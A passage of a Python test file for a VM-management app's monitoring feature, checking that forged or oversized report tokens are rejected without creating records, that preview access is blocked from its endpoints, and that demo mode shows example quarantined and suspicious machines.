    for i in range(30):
        r = anon.post("/smart/report", json={"procs": []}, headers={**H, "Authorization": f"Bearer made-up-{i}.secret"})
        assert r.status_code == 401
    assert anon.post("/smart/report", json={}, headers={**H, "Authorization": "Bearer " + "x" * 5000 + ".s"}).status_code == 401
    assert anon.post("/smart/report", json={}, headers={**H, "Authorization": f"Bearer {a}.wrong"}).status_code == 401      # a real machine that never enrolled, or the wrong key
    assert records() == before                                                                              # not one new record
    assert op.post("/api/smart/machine/made-up/release", json={"admin_password": ADM}, headers=H).status_code == 404            # and the administrator cannot make one by a slip either
    assert records() == before


def test_the_page_is_closed_to_the_public_preview():
    from vmos import previewgate

    class P:
        def owns(self, v):
            return True
    for m, p in (("GET", "/api/smart"), ("GET", "/api/smart/alert"), ("POST", "/api/smart/settings"), ("POST", "/api/smart/door"), ("GET", "/api/smart/machine/x/picture"), ("POST", "/api/smart/machine/x/release"),
                 ("POST", "/api/smart/flag/x/dismiss"), ("POST", "/api/smart/flag/x/swap")):
        assert not previewgate.decide(m, p, {}, P()), (m, p)


def test_the_demo_shows_a_quarantined_machine_a_warning_and_the_brief(site):
    app, op, core, g = site
    core.create_vm("A", 0.01, 64, 1), core.create_vm("B", 0.01, 64, 1), core.create_vm("C", 0.01, 64, 1)
    for v in core.index.vms():
        core.fw.ensure(v["id"])
    core.smart.demo = True
    ov = core.smart.overview()
    assert ov["counts"]["quarantined"] == 1 and ov["counts"]["suspicious"] == 1 and ov["brief"]["themes"] and ov["sources"][0]["ok"]
    assert core.smart.alert()["total"] == 0                                               # example alerts do not pop up by themselves
    first = ov["machines"][0]["vid"]
    assert core.smart.picture(first)["rows"]                                              # and there is a picture of normal life to look at
